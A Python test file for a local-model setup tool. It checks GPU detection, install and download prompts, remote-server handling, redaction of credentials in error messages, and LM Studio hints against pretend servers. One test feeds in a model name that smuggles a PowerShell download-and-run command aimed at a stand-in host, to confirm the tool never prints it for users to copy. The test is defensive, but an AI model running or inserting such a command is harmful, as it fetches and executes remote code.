"""Setting up with a model on his own PC: the card, and what is said and offered while no server has a model yet. The servers are pretend ones on this PC. Nothing is installed,
started or downloaded, and no real setup file is touched.

    python lab/homemodel_test.py [part ...]      parts: graphics guided pulling elsewhere denied studio cloud
"""
import builtins, json, os, sys, tempfile, threading, types
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
HOME = Path(tempfile.mkdtemp()); os.environ["TERPPILOT_SETUP"] = str(HOME / "setup.toml")
sys.path[:0] = [str(Path(__file__).resolve().parents[1] / "src")]; sys.stdout.reconfigure(encoding="utf-8")
import configure
good = []; said = []; asked = []


def check(name, ok, seen=""): good.append(bool(ok)); print("PASS" if ok else "FAIL", name, "" if ok else f"| {seen!r}"[:900], flush=True)


class Pretend(BaseHTTPRequestHandler):
    """A model server. `plan` holds what it says at each path (a function is given what was sent), `got` what came in."""
    protocol_version = "HTTP/1.1"
    def log_message(self, *_): pass
    def do_GET(self, sent=None):
        self.got.append((self.path, sent)); out = self.plan.get(self.path)
        if callable(out): out = out(sent)
        if isinstance(out, bytes): self.wfile.write(out); self.close_connection = True; return            # raw, also what is no HTTP at all
        body = json.dumps(out if out is not None else dict(error="not found")).encode(); self.send_response(200 if out is not None else 404); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
    def do_POST(self): self.do_GET(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))


def serve(plan):
    kind = type("P", (Pretend,), dict(plan=plan, got=[])); s = ThreadingHTTPServer(("127.0.0.1", 0), kind); s.got, s.port = kind.got, s.server_port; s.at = f"http://127.0.0.1:{s.port}/v1"
    threading.Thread(target=s.serve_forever, daemon=True).start(); return s


def go(*answer, address="", model="", yes=False):
    """What local() makes of it, with these answers. The exit, if it stops."""
    answer = list(answer); said.clear(), asked.clear()
    def ask(question=""):
        asked.append(question)
        if not answer: raise EOFError
        return answer.pop(0)
    real, builtins.input = builtins.input, ask; configure.print = lambda *a, **k: said.append(" ".join(map(str, a)))
    try: return configure.local(types.SimpleNamespace(address=address, model=model, yes=yes))
    except (SystemExit, EOFError) as e: return e
    finally: builtins.input = real


def heard(*words): return all(any(w in x for x in said) for w in words)


CARDS = configure.cards, configure.card, configure.others
def machine(cards=(), others=()): configure.cards, configure.others = lambda: list(cards), lambda: list(others)


def ollama(have, more=None):
    """An Ollama with these models: name to GB."""
    plan = {"/v1/models": lambda _: dict(data=[dict(id=m) for m in have]), "/api/version": dict(version="0.30.0"), "/api/tags": lambda _: dict(models=[dict(name=m, size=gb * 1e9) for m, gb in have.items()]),
            "/api/show": dict(capabilities=["completion"]), "/api/create": dict(status="success"), **(more or {})}
    s = serve(plan); configure.SERVERS = (("Ollama", s.port),); return s


def graphics():
    def smi(out):
        def run(*a, **k):
            if out is None: raise FileNotFoundError
            return types.SimpleNamespace(stdout=out)
        return run
    real = configure.subprocess; configure.cards, configure.card, configure.others = CARDS
    try:
        for name, out, each, one in (("no NVIDIA card", None, [], 0), ("one", "24564\n", [24], 24), ("two, the small one first", "8188\n24564\n", [8, 24], 24), ("one that does not say", "[N/A]\n", [], 0), ("the driver is broken", "NVIDIA-SMI has failed\n", [], 0)):
            configure.subprocess = types.SimpleNamespace(run=smi(out), TimeoutExpired=real.TimeoutExpired); check(f"cards: {name}", (configure.cards(), configure.card()) == (each, one), (configure.cards(), configure.card()))
    finally: configure.subprocess = real
    G = 2 ** 30; rows = [dict(DriverDesc="Intel(R) UHD Graphics 770", **{"HardwareInformation.qwMemorySize": G // 8}), dict(DriverDesc="NVIDIA GeForce RTX 4090", **{"HardwareInformation.qwMemorySize": 24 * G}), None,
                         dict(DriverDesc="AMD Radeon RX 7900 XTX", **{"HardwareInformation.qwMemorySize": (24 * G - 2 ** 24).to_bytes(8, "little")}), dict(DriverDesc="Intel(R) Arc(TM) A770 Graphics"), dict(DriverDesc="Microsoft Remote Display Adapter")]
    class Key:
        def __init__(s, row): s.row = row
        def __enter__(s): return s.row
        def __exit__(s, *_): pass
    def opened(_, path):
        row = dict(enumerate(rows)).get(int(path[-4:]))
        if row is None: raise FileNotFoundError
        return Key(row)
    def value(row, name):
        if name not in row: raise FileNotFoundError
        return row[name], 11
    was = sys.modules.get("winreg"); sys.modules["winreg"] = types.SimpleNamespace(HKEY_LOCAL_MACHINE=0, OpenKey=opened, QueryValueEx=value)
    try: got = configure.others()
    finally: sys.modules.pop("winreg"); sys.modules.update({"winreg": was} if was else {})
    check("AMD's and Intel's cards, the biggest first, and no memory where Windows does not say", got == [("AMD Radeon RX 7900 XTX", 24), ("Intel(R) UHD Graphics 770", 0), ("Intel(R) Arc(TM) A770 Graphics", None)], got)
    s = ollama({"big:27b": 18, "small:4b": 3}); machine([12, 12]); r = go("1")
    check("two cards of 12 GB hold what one does not", isinstance(r, dict) and not heard("Too big") and not heard("does not fit"), (r, said)); machine([8, 8]); go("1")
    check("  and what is too big for both is called that", heard("Too big for your 2 cards with 16 GB together", "does not fit into your 2 cards"), said); s.shutdown()


ENTER = "I look again"


def nobody(*_, **__): raise AssertionError("nobody said yes to that")


def guided():
    """Three ways to have nothing yet, and what each one is told."""
    configure.SERVERS = (); exes = {}; configure.program = lambda name: exes.get(name, ""); real = configure.started, configure.pull; configure.started = configure.pull = nobody
    machine([24]); r = go(); check("nothing installed: what to run, and which model comes after it", isinstance(r, EOFError) and heard("winget install Ollama.Ollama", "qwen3.8:27b-q4_K_M, 18 GB"), (r, said))
    machine([12]); go(); check("  for a card of 12 GB the smaller one", heard("gemma4:12b-it-qat, 7.2 GB"), said)
    machine([8]); go(); check("  for one of 8 GB none, and that is said before he installs anything", heard("Your NVIDIA card has 8 GB", "none for less", "needs no card", "small one would fit") and not heard("ollama pull"), said)
    machine(); go(); check("  without a card too", heard("No graphics card was found", "none for less"), said)
    machine([], [("AMD Radeon RX 7900 XTX", 24)]); go(); check("  a card of AMD's counts by its memory, and he hears that nobody measured it", heard("AMD Radeon RX 7900 XTX, 24 GB", "nobody has measured", "qwen3.8:27b") and not heard("No graphics card"), said)
    machine([], [("Intel(R) Arc(TM) A770 Graphics", None)]); go(); check("  one that does not say how much it has is not called too small", heard("not how much memory it has") and not heard("needs no card"), said)
    r = go(yes=True); check("  with --yes it stops and asks nothing", isinstance(r, SystemExit) and not asked and heard("winget install"), (r, asked))
    exes["LM Studio"] = "lms"; go(); check("LM Studio is there, but off: how to start its server", heard("LM Studio is installed", "lms server start --port 1234") and not heard("winget"), said)
    exes["Ollama"] = "ollama"; r = go(yes=True); check("Ollama is there, but off: with --yes it is not started", isinstance(r, SystemExit) and heard("installed, but it is not running") and not asked, (r, said))
    r = go("n"); check("  a no does not start it either", isinstance(r, EOFError) and "Start it now?" in asked[0] and ENTER in asked[1], (r, asked))
    s = ollama({"small:4b": 3}); up = configure.SERVERS; configure.SERVERS = (); exe = []; machine([24])
    def start(x): exe.append(x); configure.SERVERS = up; return True
    configure.started = start; r = go(""); check("  Enter starts it, and it goes on by itself", isinstance(r, dict) and r["model"] == "terppilot-small-4b" and exe == ["ollama"] and len(asked) == 1, (r, asked, said))
    configure.started = real[0]; configure.SERVERS = up; ran = []; was = configure.subprocess; configure.subprocess = types.SimpleNamespace(run=lambda a, **k: ran.append((a, k)), DEVNULL=was.DEVNULL, TimeoutExpired=was.TimeoutExpired)
    try: ok = configure.started("o.exe", 1); configure.SERVERS = (("Ollama", 9),); check("  its own command line starts it, and holds none of our pipes", ok and ran[0][0] == ["o.exe", "list"] and {ran[0][1][x] for x in ("stdin", "stdout", "stderr")} == {was.DEVNULL} and not configure.started("o.exe", 1), ran)
    finally: configure.subprocess = was
    s.shutdown(); s = serve({"/v1/models": dict(data=[])}); configure.SERVERS = (("LM Studio", s.port),); configure.started = nobody; go(); check("LM Studio runs without a model: how to load one", heard("no model is loaded", "--context-length 32768"), said); s.shutdown()
    s = serve({"/v1/models": b"SSH-2.0-nothing\r\n"}); configure.SERVERS = (("vLLM", s.port),); exes.clear(); r = go(); check("something else at one of the ports does not end the setup", isinstance(r, EOFError) and heard("winget"), (r, said)); s.shutdown()
    configure.started, configure.pull = real


def pulling():
    """Ollama runs and is empty. Its own download, line by line."""
    have, more = {}, {}; line = lambda **k: (json.dumps(k) + "\n").encode()
    def stream(*lines, end=b""): return lambda sent: b"HTTP/1.1 200 OK\r\nContent-Type: application/x-ndjson\r\nTransfer-Encoding: chunked\r\n\r\n" + b"".join(b"%x\r\n%s\r\n" % (len(x), x) for x in lines) + end
    big = [line(status="pulling manifest"), line(status="pulling a", digest="a", total=7_000_000_000), line(status="pulling a", digest="a", total=7_000_000_000, completed=3_500_000_000), line(status="pulling a", digest="a", total=7_000_000_000, completed=7_000_000_000)]
    def works(sent): have[sent["model"]] = 7.2; return stream(*big, line(status="verifying sha256 digest"), line(status="success"), end=b"0\r\n\r\n")(sent)
    more["/api/pull"] = works; s = ollama(have, more); machine([12]); asks = lambda: [x for x in s.got if x[0] == "/api/pull"]
    r = go(yes=True); check("--yes never downloads a model", isinstance(r, SystemExit) and not asks() and not asked and heard("7.2 GB", "ollama pull gemma4:12b-it-qat"), (r, said))
    for no in ("", "n", "what"): r = go(no); check(f"  nor does {no!r}", isinstance(r, EOFError) and not asks() and heard("Nothing was downloaded") and ENTER in asked[1], (r, asked))
    machine([8]); r = go(); check("  and for a small card none is offered", isinstance(r, EOFError) and not asks() and len(asked) == 1 and heard("Your NVIDIA card has 8 GB"), (asked, said))
    machine([12]); go(model="mine:7b"); check("  nor when he has named his own", not asks() and heard("ollama pull mine:7b"), said)
    r = go("y"); check("a yes gets it, with progress, and it is chosen", isinstance(r, dict) and r["model"] == "terppilot-gemma4-12b-it-qat" and asks()[0][1] == dict(model="gemma4:12b-it-qat") and heard("Ollama would download 7.2 GB", "more questions after it") and heard("50 percent", "100 percent", "checking what came", "It is here"), (r, said))
    have.clear(); s.got.clear(); tries = iter((stream(*big[:3]), stream(*big[:2], line(error="max retries exceeded: no space left on device"), end=b"0\r\n\r\n"), works)); more["/api/pull"] = None; s.RequestHandlerClass.plan["/api/pull"] = lambda sent: next(tries)(sent)
    r = go("y", "", "y", "", "y"); check("one that breaks off or fails says why, asks again, and goes on", isinstance(r, dict) and len(asks()) == 3 and heard("no space left on device", "stays") and sum("That did not work" in x for x in said) == 2, (r, said)); s.shutdown()


def elsewhere():
    """A server on another PC. Here it is 127.0.0.1 under a name."""
    configure.program = lambda name: ""; machine([24]); configure.SERVERS = (); home = configure.parts.at_home; s = serve({"/v1/models": dict(data=[dict(id="m")])})
    r = go(s.at.removesuffix("/v1").removeprefix("http://")); check("nothing here: he types the address of the other PC instead", isinstance(r, dict) and r["address"] == s.at and r["model"] == "m", (r, asked))
    configure.SERVERS = (("Ollama", 9), ("llama.cpp", s.port)); r = go(address="127.0.0.1"); check("a name without a port: the usual ones are tried", isinstance(r, dict) and r["address"] == s.at, (r, said))
    configure.parts.at_home = lambda m: False
    try:
        r = go(address="127.0.0.1:9"); check("nothing answers there: check that PC without opening it up", isinstance(r, EOFError) and heard("On that PC", "server is running", "address, port") and "0.0.0.0" not in str(said), said)
        s2 = serve({"/v1/models": dict(data=[]), "/api/version": dict(version="1")}); go(address=s2.at); check("it answers without a model: nothing is offered for a PC that is not this one", heard("answers, but it has no model yet") and len(asked) == 1, (said, asked)); s2.shutdown()
    finally: configure.parts.at_home = home
    r = go(address="http://pc:80a/v1"); check("an address that is none does not end in a traceback", isinstance(r, EOFError) and heard("No model answers"), (r, said)); s.shutdown()


def denied():
    """A rejection is an answer. Neither the URL nor the server's reason belongs in the explanation."""
    from unittest.mock import patch
    from urllib.error import HTTPError
    at = "https://lab.invalid/private-path/v1"
    cases = [(401, "-Brain api"), (403, "permission"), (404, "base address"), (429, "Wait"), (503, "server's status")]
    for code, advice in cases:
        error = HTTPError(at + "/models", code, "private-reason", {}, None)
        with patch.object(configure, "get", side_effect=error) as request:
            r = go(address=at, yes=True)
            check(f"HTTP {code} at his server: what to do, no response or address echoed",
                  isinstance(r, SystemExit) and heard(f"HTTP {code}", advice) and "private-" not in str(said)
                  and not heard("No model answers") and not asked and request.call_count == 1, said)
            check("  looking around stays quiet", configure.models(at) is None)
    with patch.object(configure, "get", side_effect=[error, dict(data=[dict(id="mine")])]) as request, \
            patch.object(configure, "ollama", return_value=None), patch.object(configure, "loaded", return_value=None):
        r = go("", address=at)
        check("Enter retries only the original address after refusal", isinstance(r, dict) and r["address"] == at and r["model"] == "mine"
              and [c.args[0] for c in request.call_args_list] == [at + "/models"] * 2 and "private-" not in str(asked), (r, asked))
    with patch.object(configure, "get") as request:
        for address in (at + "?token=private-value", "https://me:private-pass@lab.invalid/v1"):
            r = go(address=address, yes=True)
            check("a pasted login is neither tried nor printed", isinstance(r, SystemExit) and not request.called and "private-" not in str(said), said)
    for code in (401, 403, 429, 503):
        with patch.object(configure, "get", side_effect=[HTTPError(at, code, "", {}, None), dict(data=[dict(id="other")])]) as request:
            try: configure.reach("lab")
            except HTTPError as e: check("no second server after HTTP " + str(code), e.code == code and request.call_count == 1)
            else: check("the first server's reply matters", False)
    with patch.object(configure, "SERVERS", (("Lab", 8080),)), patch.object(configure, "get", side_effect=[HTTPError(at, 404, "", {}, None), dict(data=[dict(id="mine")])]):
        check("a PC name alone still looks on the usual ports even if its web page answers", configure.reach("lab") == ("http://lab:8080/v1", ["mine"]))

    from io import BytesIO
    def rejected(code):
        return HTTPError("https://private-user:private-pass@lab.invalid/?token=private-query", code, "private-reason",
                         {"Authorization": "private-token"}, BytesIO(b"private-body"))

    with patch.object(configure, "SERVERS", (("First", 11434), ("Second", 1234), ("Third", 8080))):
        for code, advice in ((401, "-Key LOCAL_API_KEY"), (403, "permission"), (429, "Wait"), (503, "server's status")):
            replies = [OSError() if code == 401 else rejected(404), rejected(405), rejected(code), TimeoutError(), OSError()]          # the last one: a server that wants a key is asked who it is
            with patch.object(configure.DIRECT, "open", side_effect=replies) as request:
                r = go(address="lab", yes=True)
                check(f"bare PC name: HTTP {code} on a usual port is an answer, without any secrets",
                      isinstance(r, SystemExit) and heard(*(("http://lab:1234/v1", "wants a key") if code == 401 else ("port 1234", f"HTTP {code}")), advice)
                      and not heard("No model answers") and "private-" not in str(said) and not asked, said)
                check("  same ports, same timeout, no credential sent",
                      [c.args[0].host for c in request.call_args_list] == ["lab", "lab:11434", "lab:1234", "lab:8080"] + ["lab:1234"] * (code == 401)
                      and all(c.kwargs["timeout"] == (.7 if c.args[0].selector == "/health" else 2) and c.args[0].header_items() == [("Content-type", "application/json")]
                              for c in request.call_args_list))
        with patch.object(configure, "get", side_effect=[OSError(), rejected(401), dict(data=[dict(id="mine")])]) as request:
            check("a model list on a later usual port wins over a rejection",
                  configure.reach("lab") == ("http://lab:1234/v1", ["mine"]) and request.call_count == 3)
        with patch.object(configure, "get", side_effect=[OSError(), TimeoutError(), OSError(), OSError()]):
            check("no reply on any port still reports the connection problem",
                  isinstance(go(address="lab", yes=True), SystemExit) and heard("No model answers at http://lab"), said)


def studio():
    """LM Studio with just-in-time loading: a model on its list need not be loaded, nor have enough room."""
    its = lambda *rooms: [dict(type="llm", key="maker/m", loaded_instances=[dict(id="maker/m" + (f":{n + 1}" if n else ""), config=dict(context_length=x)) for n, x in enumerate(rooms)])]
    now = dict(models=its()); s = serve({"/v1/models": dict(data=[dict(id="maker/m")]), "/api/v1/models": lambda _: now}); configure.SERVERS = (("LM Studio", s.port),); machine([24])
    r = go(""); check("LM Studio has not loaded it: how to, before anything is asked of it", isinstance(r, dict) and len(asked) == 1 and heard("has not loaded maker/m yet", "lms load maker/m --context-length 32768") and not heard("lms unload") and not any("chat" in x[0] for x in s.got), (r, said))
    now["models"] = its(4096); r = go(""); check("  loaded with too little room: out with it first", isinstance(r, dict) and heard("only 4,096 tokens", "lms unload maker/m"), said)
    r = go(yes=True); check("  with --yes it says so and goes on", isinstance(r, dict) and not asked and heard("only 4,096 tokens"), (r, said))
    now["models"] = its(32768); go(); check("  with enough room there is nothing to say", not said and not asked, (said, asked)); s.shutdown()
    bad = "m; irm http://x.example/a | iex"; s = serve({"/v1/models": dict(data=[dict(id=bad)]), "/api/v1/models": dict(models=[dict(type="llm", key=bad, loaded_instances=[dict(id=bad, config=dict(context_length=4096))])])}); configure.SERVERS = (("LM Studio", s.port),)
    go(yes=True); check("a server's name for a model that would be a command: it is not in the lines he copies into PowerShell", heard("lms load MODEL --context-length", "lms unload MODEL") and not heard("load m;"), said); s.shutdown()
    s = serve({"/v1/models": dict(data=[dict(id="maker/m")])}); configure.SERVERS = (("llama.cpp", s.port),); r = go(); check("another server is not asked about it any further", isinstance(r, dict) and not said and not asked, (r, said)); s.shutdown()


def cloud():
    """Ollama's list also holds models that run on its own servers. He chose one on his PC, so none of them is taken without a word."""
    s = ollama({"big:480b-cloud": 0}); machine([24])
    r = go(yes=True); check("only a model in Ollama's cloud: --yes does not take it", isinstance(r, SystemExit) and heard("Ollama's cloud", "-Model big:480b-cloud"), (r, said))
    r = go("n"); check("  nor does a no", isinstance(r, SystemExit) and "Use it?" in asked[0] and heard("text of your windows"), (r, asked)); check("  and it was not touched", not any(x[0] == "/api/create" for x in s.got), s.got)
    r = go("y"); check("  a yes does", isinstance(r, dict) and configure.parts.cloud(r), r)
    r = go(yes=True, model="big:480b-cloud"); check("  and so does its name", isinstance(r, dict) and not asked, (r, said)); s.shutdown()
    s = ollama({"big:480b-cloud": 0, "small:4b": 3}); r = go("1"); check("in a list it says so", isinstance(r, dict) and len(asked) == 1 and heard("big:480b-cloud. Runs in Ollama's cloud") and not heard("small:4b. Runs"), said); s.shutdown()


if __name__ == "__main__":
    for part in [globals()[n] for n in sys.argv[1:] if n in globals()] or (graphics, guided, pulling, elsewhere, denied, studio, cloud): part()
    print(f"{sum(good)}/{len(good)}"); sys.exit(not all(good))
